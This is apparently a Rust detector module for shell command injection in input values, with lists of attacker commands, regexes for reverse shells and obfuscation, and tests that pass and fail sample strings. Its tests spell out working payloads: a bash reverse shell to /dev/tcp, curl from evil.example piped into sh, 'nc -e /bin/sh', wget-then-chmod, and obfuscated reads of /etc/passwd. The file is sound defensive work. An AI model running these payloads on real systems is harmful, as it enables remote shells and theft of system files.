//! Command injection read as a shell would: wherever a value starts a new
//! command (after `;`, `|`, `&&`, `||`, `&`, a line break, inside `$(…)` or
//! backticks), the word there is taken with the quoting and `${IFS}` tricks
//! undone (`c'a't`, `c\at`, `/bin/c?t`, `{cat,/etc/passwd}`) and looked up
//! among the commands an attacker runs. A word that is also English ("id",
//! "cat", "ping") counts only with what a command has after it: an option,
//! a path, nothing at all, or another separator, so "Note; id card" stays a
//! sentence. What the command reaches for (`/etc/passwd`, `/dev/tcp`, a
//! download piped into a shell) makes it certain.

use super::{Finding, CERTAIN, STRONG, WEAK};
use regex::Regex;
use std::sync::LazyLock;

/// Commands that are rarely an English word.
const UNMISTAKABLE: &[&str] = &[
    "whoami", "uname", "wget", "curl", "bash", "zsh", "dash", "ksh", "csh", "tcsh", "ncat", "netcat", "nslookup", "powershell", "pwsh", "python", "python2", "python3",
    "perl", "ruby", "php", "busybox", "chmod", "chown", "ifconfig", "ipconfig", "systeminfo", "base64", "xxd", "printenv", "socat", "telnet", "tftp", "certutil",
    "bitsadmin", "mshta", "rundll32", "regsvr32", "wmic", "cscript", "wscript", "nohup", "mkfifo", "passwd", "useradd", "crontab", "netstat", "hostname", "getent",
    "lsof", "tasklist", "taskkill", "uptime", "/bin/sh", "cmd.exe", "nc.exe",
];
/// Commands that are also words, and need a command's shape to count.
const AMBIGUOUS: &[&str] = &["id", "ls", "cat", "nc", "sh", "ping", "sleep", "echo", "env", "rm", "dir", "type", "net", "set", "whoami", "pwd", "head", "tail", "more", "less", "find", "kill", "touch", "dig", "host", "cmd", "ver", "time", "su", "sudo", "ps", "w", "who", "file", "tee", "cp", "mv", "cd"];

static SENSITIVE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)/etc/(passwd|shadow|group|hosts|issue|sudoers)\b|/dev/(tcp|udp)/|/proc/self/|\s-e\s+/bin/|\s-c\s+['\x22]|>\s*&\s*/dev/|\bwin\.ini\b|\\windows\\|\.ssh/|id_rsa|\bnet\s+user\b|-enc(odedcommand)?\s+[a-z0-9+/=]{12,}|\bsocket\s*\.|\bexec\s*\(|https?://\S+.*\|\s*(ba|z|da)?sh\b|https?://\S+\s+-o\s+/tmp/|/tmp/\S+\s*;?\s*chmod").unwrap()
});
static REVERSE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)/dev/(tcp|udp)/[\w.\-]+/\d+|\b(nc|ncat|netcat)\b[^\n]{0,40}\s-[a-z]*e\s|\bbash\s+-i\b[^\n]{0,30}>&|\bmkfifo\b[^\n]{0,60}\b(nc|sh)\b|\bsocat\b[^\n]{0,60}exec:|\b(curl|wget)\b[^\n|;]{0,160}\|\s*(sudo\s+)?(ba|z|da)?sh\b|\bpython[23]?\s+-c\s+['\x22]import\s+(socket|os|pty)|\bperl\s+-e\s+['\x22]use\s+socket").unwrap()
});
/// Wildcards for a binary (`/???/c?t`, `/b??/s?`), brace expansion of a command.
static OBFUSCATED: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"/[?*a-z]{1,4}/[a-z?*]*[?*][a-z?*]*(\s|$)|\{\s*(cat|ls|id|wget|curl|nc|bash|sh)\s*,\s*[-/.~$]|\$\{?IFS\}?|\$\{PATH:\d|\\x[0-9a-f]{2}\\x").unwrap());

/// A word with shell quoting undone: `c'a't`, `c"a"t`, `c\at`, `$@`, `${x}`.
fn unquote(w: &str) -> String {
    let w = w.replace("$@", "").replace("${x}", "").replace("$()", "");
    w.chars().filter(|c| !matches!(c, '\'' | '"' | '\\')).collect::<String>().to_ascii_lowercase()
}

fn separator(b: &[u8], i: usize, short: bool) -> Option<usize> {
    match b[i] {
        b';' => Some(1),
        b'|' => Some(if b.get(i + 1) == Some(&b'|') { 2 } else { 1 }),
        b'&' if b.get(i + 1) == Some(&b'&') => Some(2),
        // a single & starts a command only where it is not "Tom & Jerry"
        b'&' => (i == 0 || !b[i - 1].is_ascii_whitespace() || b.get(i + 1).is_some_and(|c| !c.is_ascii_whitespace())).then_some(1),
        b'\n' | b'\r' if short => Some(1),
        b'`' => Some(1),
        b'$' if b.get(i + 1) == Some(&b'(') => Some(2),
        b'(' if i > 0 && matches!(b[i - 1], b'<' | b'>') => Some(1),
        _ => None,
    }
}

/// Command injection findings for one value; `short` is a field that is an
/// argument, not prose (a line break there starts a command too).
pub fn detect(value: &str, short: bool) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut add = |points: u32, why: String| out.push(Finding { rule: "100004", points, why });
    if REVERSE.is_match(value) {
        add(CERTAIN, "a reverse shell or a download run by a shell".into());
    }
    let v = value.replace("${IFS}", " ").replace("$IFS$9", " ").replace("$IFS", " ").replace('\t', " ");
    let b = v.as_bytes();
    let mut i = 0;
    let mut seen = 0;
    while i < b.len() && seen < 512 {
        let Some(len) = separator(b, i, short) else {
            i += 1;
            continue;
        };
        let sep = v[i..i + len].to_string();
        // `1`id``: a backtick stuck to the value before it substitutes; one
        // after a space opens a code span as often ("run `ls` to see")
        let stuck = i > 0 && !b[i - 1].is_ascii_whitespace();
        let subst = sep == "$(" || sep == "`";
        let mut j = i + len;
        while j < b.len() && (b[j] == b' ' || b[j] == b'(' || b[j] == b'{') {
            j += 1;
        }
        let end = v[j..].find(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | ')' | '`' | '<' | '>' | ',' | '}')).map(|p| j + p).unwrap_or(v.len());
        i += len;
        if end == j {
            continue;
        }
        seen += 1;
        let word = unquote(&v[j..end]);
        // the binary's name, also when given with its path
        let name = word.rsplit('/').next().unwrap_or(&word).to_string();
        let binpath = ["/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/usr/local/bin/"].iter().any(|p| word.starts_with(p));
        let line_end = v[end..].find(['\n', ';', '|', '`']).map(|p| end + p).unwrap_or(v.len());
        let args = v[end..line_end].trim();
        let args = &args[..args.char_indices().nth(200).map(|(k, _)| k).unwrap_or(args.len())];
        let lower_args = args.to_ascii_lowercase();
        let first_digit = args.bytes().next().is_some_and(|c| c.is_ascii_digit());
        let shaped = args.is_empty()
            || ["-", "/", "./", "~", ">", "<", "$", "c:\\", "http"].iter().any(|p| lower_args.starts_with(p))
            || (matches!(name.as_str(), "sleep" | "ping") && first_digit);
        let known = UNMISTAKABLE.contains(&name.as_str()) || (AMBIGUOUS.contains(&name.as_str()) && (shaped || subst)) || binpath;
        if !known {
            continue;
        }
        let what = format!("runs `{name}` after '{}'", sep.trim());
        let line = unquote(&v[j..line_end]);
        if SENSITIVE.is_match(&line) || SENSITIVE.is_match(&v[j..line_end]) {
            add(CERTAIN, format!("{what} on a sensitive target"));
        } else if sep == "`" && !(short && stuck) {
            // `ls` in Markdown is a code span as often as a substitution
            add(WEAK, what);
        } else {
            add(STRONG, what);
        }
    }
    if OBFUSCATED.is_match(&value.to_ascii_lowercase()) || OBFUSCATED.is_match(value) {
        add(STRONG, "an obfuscated command (wildcards, brace expansion, $IFS)".into());
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn worst(v: &str) -> u32 {
        detect(v, true).iter().map(|f| f.points).max().unwrap_or(0)
    }

    #[test]
    fn injections() {
        for v in [
            "8.8.8.8; cat /etc/passwd",
            "x|bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "1;curl http://evil.example/x.sh | sh",
            "a&&nc -e /bin/sh 10.0.0.1 4444",
            "$(cat /etc/shadow)",
            "127.0.0.1\nwget http://evil.example/x -O /tmp/x; chmod +x /tmp/x",
            ";c'a't /e't'c/pa's'swd",
            "|| python3 -c 'import socket,os,pty'",
            "1;cat${IFS}/etc/passwd",
        ] {
            assert_eq!(worst(v), CERTAIN, "{v}: {:?}", detect(v, true));
        }
        for v in ["8.8.8.8;id", "x|whoami", "1 && uname -a", "$(whoami)", "x; ls -la", ";/bin/ls", "a|/???/c?t /???/p??s??", "{cat,/etc/hostname}", "& dir c:\\", "| type c:\\boot.ini", "x;sleep 5"] {
            assert!(worst(v) >= STRONG, "{v}: {:?}", detect(v, true));
        }
    }

    #[test]
    fn sentences() {
        for v in [
            "Note; id card needed",
            "Tom & Jerry: cat and mouse",
            "fish | chips | peas",
            "salt & pepper; cat food",
            "a;b;c",
            "R&D; ping pong table",
            "run `ls` to see",
            "1 & 2",
            "C++ && Rust",
            "price: $(5) each",
            "it's {cat, dog}",
        ] {
            assert!(worst(v) < STRONG, "{v}: {:?}", detect(v, true));
        }
    }
}
